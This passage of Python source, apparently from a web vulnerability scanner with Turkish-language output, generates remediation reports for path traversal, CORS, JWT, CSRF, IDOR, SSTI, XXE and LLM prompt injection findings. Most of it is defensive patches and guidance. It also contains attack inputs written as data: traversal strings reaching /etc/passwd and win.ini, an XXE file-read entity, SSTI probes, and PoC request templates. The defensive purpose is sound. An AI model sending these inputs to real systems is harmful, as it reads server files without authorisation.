                remediation_strategy="Path Canonicalization Verification, Whitelist Mapping, or Storage of Files in Cloud Buckets with UUID keys.",
                priority_level="HIGH - P1",
                code_patches={
                    "python": FrameworkPatch(
                        language_name="Python",
                        framework_title="pathlib.Path.resolve() Security Pattern",
                        file_path_hint="app/routers/downloads.py",
                        vulnerable_code=f"file_path = os.path.join(BASE_DIR, {param})\nreturn FileResponse(file_path)",
                        secure_code="""from pathlib import Path

BASE_DIR = Path("/var/www/uploads").resolve()

def get_safe_file_path(filename: str) -> Path:
    # 1. Yolu çöz ve tüm sembolik bağları / .. karakterlerini netleştir
    target_path = (BASE_DIR / filename).resolve()

    # 2. Çözümlenen yolun BASE_DIR sınırları içinde kaldığını doğrula
    if not target_path.is_relative_to(BASE_DIR):
        raise PermissionError("Erişim Reddedildi: Dizin sınırları dışına çıkılamaz.")

    if not target_path.is_file():
        raise FileNotFoundError("Dosya bulunamadı.")

    return target_path""",
                        code_diff_explanation="`Path.resolve()` yolu mutlak adrese dönüştürür. `is_relative_to(BASE_DIR)` ile dosyanın hedeflenen güvenli klasörün dışına çıkmadığı matematiksel olarak doğrulanır.",
                        best_practices_note="Kullanıcıdan doğrudan dosya adı almak yerine veritabanında rastgele üretilmiş bir UUID (`file_id`) tutun ve diskteki dosyayı bu UUID ile eşleştirin.",
                    ),
                    "nodejs": FrameworkPatch(
                        language_name="JavaScript/Node.js",
                        framework_title="path.resolve & path.basename",
                        file_path_hint="src/controllers/downloadController.js",
                        vulnerable_code=f'const filePath = path.join("/var/www/uploads", req.query.{param});\nres.sendFile(filePath);',
                        secure_code="""const path = require('path');
const BASE_DIR = path.resolve('/var/www/uploads');

function downloadFile(req, res) {
  // Sadece dosya adını al, dizin atlama karakterlerini buda
  const safeName = path.basename(req.query.file);
  const targetPath = path.resolve(BASE_DIR, safeName);

  if (!targetPath.startsWith(BASE_DIR)) {
    return res.status(403).json({ error: 'Yetkisiz dizin erişimi' });
  }
  res.sendFile(targetPath);
}""",
                        code_diff_explanation="`path.basename` gelen yoldaki tüm `../` karakterlerini sıyırarak yalnızca saf dosya adını bırakır.",
                        best_practices_note="Dosyaları yerel dosya sistemi yerine AWS S3 / Google Cloud Storage gibi nesne depolarında saklayın.",
                    ),
                },
                waf_virtual_patch='SecRule ARGS:file "@rx (?:\\.\\./|\\.\\.\\\\)" "id:100018,deny,status:403"',
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` dosya okuma mantığını açın.",
                    "2. `pathlib.Path.resolve()` kullanarak mutlak dosya yolunu elde edin.",
                    "3. `target_path.is_relative_to(BASE_DIR)` denetimi ile dosyanın güvenli dizinde olduğunu kesinleştirin.",
                    "4. `os.path.basename()` fonksiyonunu kullanarak gelen girdideki klasör ayırıcıları temizleyin.",
                    "5. Dosya isimlerini veritabanı ID'si veya UUID ile eşleyerek doğrudan dosya adı parametresi kabul etmekten kaçının.",
                ],
                verification_checklist=[
                    "Birim Testi: `../../../../etc/passwd` parametresiyle çağrıldığında `PermissionError` fırlattığı doğrulandı.",
                    "Windows Traversal Testi: `..\\..\\..\\windows\\win.ini` denemelerinin de engellendiği test edildi.",
                    "Meşru İndirme Testi: Geçerli `document.pdf` dosyasının başarıyla indirilebildiği doğrulandı.",
                ],
                defense_in_depth_advice=[
                    "Web sunucusu işletim sistemi kullanıcısının sistem dizinlerinde (`/etc`, `/var`, `/home`) sadece `chmod 000` / erişimsiz olmasını sağlayın.",
                    "Chroot jail veya Docker container mimarisiyle dosya sistemi görünürlüğünü izole edin.",
                ],
                standards_references=[
                    "CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')",
                    "OWASP Top 10 (2021) - A01: Broken Access Control",
                    "OWASP ASVS v4.0.3 - V12.3.1 (File Path Validation)",
                ],
            ),
        )

    # =========================================================================
    # 6. GENERIC / FALLBACK AUDIT
    # =========================================================================
    @classmethod
    def _analyze_generic(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(
            finding, "resource"
        )
        endpoint = finding.endpoint or finding.url or "/api/resource"

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity=finding.severity.value
            if hasattr(finding.severity, "value")
            else str(finding.severity),
            category=finding.category or "Web Security",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=layer,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="Güvenlik açığının tespit edildiği hedef uç nokta ve parametre.",
                context_blueprint=f"{method} {endpoint} HTTP/1.1\nHost: target.corp\nUser-Agent: NetSpecter/2.0",
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Eksik Güvenlik Doğrulaması ve Yapılandırma Eksikliği",
                flaw_summary=(
                    f"'{finding.title}' güvenlik bulgusu, sunucu tarafında eksik girdi doğrulaması, "
                    "güvensiz varsayılan yapılandırma veya yetersiz erişim denetimi mekanizmasından kaynaklanmaktadır."
                ),
                code_level_flaw="Güvenlik standartlarına (OWASP / CIS Benchmarks) aykırı yapılandırma veya yazılım mantığı hatası.",
                underlying_mechanism="İstemciden gelen istek veya sunucunun dışa dönük davranışı en iyi güvenlik pratiklerine (Least Privilege / Secure Defaults) uygun işletilmemektedir.",
                vulnerable_language="generic",
                vulnerable_code_snippet=f"# İlgili uç nokta konfigürasyonu veya kod bloğu:\n{endpoint}",
                vulnerable_code_explanation="Uygulama veya sunucu parametresi güvenli varsayılanlarla yapılandırılmamıştır.",
                why_defenses_failed="Derinlemesine savunma (Defense-in-depth) prensipleri uygulanmamıştır.",
                flaw_breakdown_steps=[
                    f"1. İstemci `{endpoint}` adresine istek gönderir.",
                    "2. Sunucu güvenlik kontrollerini yeterli derinlikte yapmadan yanıt üretir.",
                    "3. Zafiyet göstergesi yanıtta tespit edilir.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name=finding.title,
                threat_actor_profile="Harici veya yetkisiz saldırgan.",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Hedef İncelemesi",
                        adversary_action=f"`{endpoint}` uç noktası taranır ve incelenir.",
                        server_response="Zafiyet göstergesi döner.",
                        tactical_objective="Güvenlik açığını doğrulamak.",
                    )
                ],
                payload_dissection={"Hedef Parametre": param, "Etkilenen Uç Nokta": endpoint},
                raw_http_request=f"{method} {endpoint} HTTP/1.1\nHost: target.corp\nUser-Agent: NetSpecter-PoC",
                raw_http_response='HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"status": "vulnerable"}',
                reproducible_curl=f'curl -i -k -X {method} "https://target.corp{endpoint}"',
                python_poc_script=f'import requests\nresp = requests.{method.lower()}("https://target.corp{endpoint}", verify=False)\nprint(resp.status_code, resp.text[:200])',
                blast_radius_technical="Yetkisiz veri erişimi, bilgi ifşası veya servis güvenliğinin zedelenmesi.",
                blast_radius_business="Kurumsal güvenlik standartlarına uyumsuzluk ve operasyonel risk.",
                cvss_breakdown={"Severity": str(finding.severity)},
            ),
            remediation_playbook=RemediationPlaybook(
                remediation_strategy=finding.remediation
                or "Review configuration and enforce secure defaults.",
                priority_level=str(finding.severity),
                code_patches={
                    "generic": FrameworkPatch(
                        language_name="Configuration",
                        framework_title="Generic Security Hardening",
                        file_path_hint="config/security.conf",
                        vulnerable_code="# Güvensiz varsayılan yapılandırma",
                        secure_code=f"# Güvenli yapılandırma: {finding.remediation}",
                        code_diff_explanation="En iyi güvenlik pratiklerine uygun sıkılaştırma uygulandı.",
                        best_practices_note="Sürekli güvenlik taraması ve statik kod analizi yapın.",
                    )
                },
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` rotasını inceleyin.",
                    f"2. Önerilen düzeltmeyi uygulayın: {finding.remediation}",
                    "3. Değişiklikleri test ortamında doğrulayın.",
                ],
                verification_checklist=["İlgili uç noktanın güvenli yanıt döndürdüğü test edildi."],
                defense_in_depth_advice=["En az yetki (Least Privilege) prensibini uygulayın."],
                standards_references=[
                    finding.owasp_tag or "OWASP Top 10",
                    finding.cwe_id or "CWE-General",
                ],
            ),
        )

    # Placeholders for CORS, JWT, CSRF, Security Headers, AI Vulnerabilities
    @classmethod
    def _analyze_cors(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "CORS Misconfiguration"
        d.root_cause.flaw_title = "Güvensiz Origin Doğrulaması & Kimlik Bilgisi Paylaşımı (CORS Arbitrary Origin Reflection)"
        d.root_cause.flaw_summary = "Sunucu gelen 'Origin' başlığını doğrulamadan 'Access-Control-Allow-Origin' başlığına yansıtmakta ve 'Access-Control-Allow-Credentials: true' bayrağı ile kurbanın tarayıcısındaki oturum verilerini saldırganın sitesine açmaktadır."
        d.remediation_playbook.remediation_strategy = "Katı Origin Beyaz Listesi (Whitelist) Kullanımı ve Güvensiz 'null' / 'wildcard' Kullanımının Engellenmesi."
        return d

    @classmethod
    def _analyze_jwt(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "Broken Authentication / JWT"
        d.root_cause.flaw_title = "Zayıf JWT İmza Doğrulaması veya alg:none Kabulü"
        d.root_cause.flaw_summary = "Sunucu JWT token'larını imzasız (`alg: none`) veya zayıf simetrik anahtarlar ile doğrulamakta, saldırganın istediği kullanıcı kimliğini (sub/role: admin) taklit etmesine izin vermektedir."
        d.remediation_playbook.remediation_strategy = "Katı Algoritma Zorlaması (Strict Algorithm Whitelisting RS256/ES256) ve Yüksek Entropili Sır Kullanımı."
        return d

    @classmethod
    def _analyze_csrf(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "Cross-Site Request Forgery (CSRF)"
        d.root_cause.flaw_title = "Durum Değiştiren İsteklerde Anti-CSRF Token Eksikliği"
        d.root_cause.flaw_summary = "Kullanıcı adına hassas işlem (parola değiştirme, e-posta güncelleme, para transferi) yapan POST isteklerinde kriptografik Anti-CSRF token doğrulaması yapılmamaktadır."
        d.remediation_playbook.remediation_strategy = (
            "Synchronizer Token Pattern veya SameSite=Strict / Lax Çerez Koruması."
        )
        return d

    @classmethod
    def _analyze_security_headers(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "Missing Security Headers"
        d.root_cause.flaw_title = "Kritik HTTP Güvenlik Başlıklarının Eksikliği"
        d.root_cause.flaw_summary = "Sunucu HSTS (HTTP Strict Transport Security), Content-Security-Policy (CSP), X-Frame-Options veya X-Content-Type-Options başlıklarını göndermemektedir."
        d.remediation_playbook.remediation_strategy = (
            "Tüm Yanıtlarda Katı Güvenlik Başlıklarının Enjekte Edilmesi (Nginx / Cloudflare)."
        )
        return d

    @classmethod
    def _analyze_ai_vulnerability(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "AI / LLM Security"
        d.root_cause.flaw_title = (
            "LLM İstem Enjeksiyonu ve Doğrulanmamış Araç Yürütmesi (Excessive Agency)"
        )
        d.root_cause.flaw_summary = "Yapay zeka modeli, kullanıcıdan gelen untrusted girdileri sistem direktiflerinden ayıramamakta ve sınırlandırılmamış araç parametrelerini işletim sistemi veya veritabanı üzerinde çalıştırmaktadır."
        d.remediation_playbook.remediation_strategy = "NVIDIA NeMo Guardrails, Kriptografik Sistem Sınırları ve Pydantic Araç Şema Kısıtlamaları."
        return d

    @classmethod
    def _analyze_idor(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "Broken Object Level Authorization (IDOR)"
        d.root_cause.flaw_title = "Eksik Nesne Düzeyinde Yetkilendirme Kontrolü (BOLA / IDOR)"
        d.root_cause.flaw_summary = "Kullanıcı parametredeki ID değerini değiştirdiğinde, sunucu oturum açmış kullanıcının o nesneye erişim yetkisini doğrulamadan veriyi servis etmektedir."
        d.remediation_playbook.remediation_strategy = "Veritabanı Sorgularında Kullanıcı Kimliği Doğrulaması (`WHERE id = :id AND owner_id = :current_user`)."
        return d

    @classmethod
    def _analyze_ssti(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "Server-Side Template Injection (SSTI)"
        d.root_cause.flaw_title = "Şablon Motoru İçine Doğrudan Kullanıcı İfadesi Enjeksiyonu"
        d.root_cause.flaw_summary = "Uygulama Jinja2, Twig veya Thymeleaf şablon dizesini dinamik oluşturmakta ve kullanıcının `{{7*7}}` veya `{{config.__class__}}` gibi ifadelerle RCE elde etmesine yol açmaktadır."
        d.remediation_playbook.remediation_strategy = "Şablonları statik dosyalarda tutmak ve girdileri yalnızca veri parametresi olarak bağlamak."
        return d

    @classmethod
    def _analyze_xxe(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        d = cls._analyze_generic(finding)
        d.category = "XML External Entity (XXE)"
        d.root_cause.flaw_title = (
            "XML Ayrıştırıcısında Dış Varlık (External Entity) Çözümlemesinin Açık Olması"
        )
        d.root_cause.flaw_summary = "XML ayrıştırıcısı `<!DOCTYPE ... [ <!ENTITY xxe SYSTEM 'file:///etc/passwd'> ]>` ifadelerini çözümlemekte ve sunucu yerel dosyalarını veya iç ağ isteklerini tetiklemektedir."
        d.remediation_playbook.remediation_strategy = "XML ayrıştırıcısında `disallow-doctype-decl = true` ve DTD çözümlemesinin tamamen kapatılması."
        return d
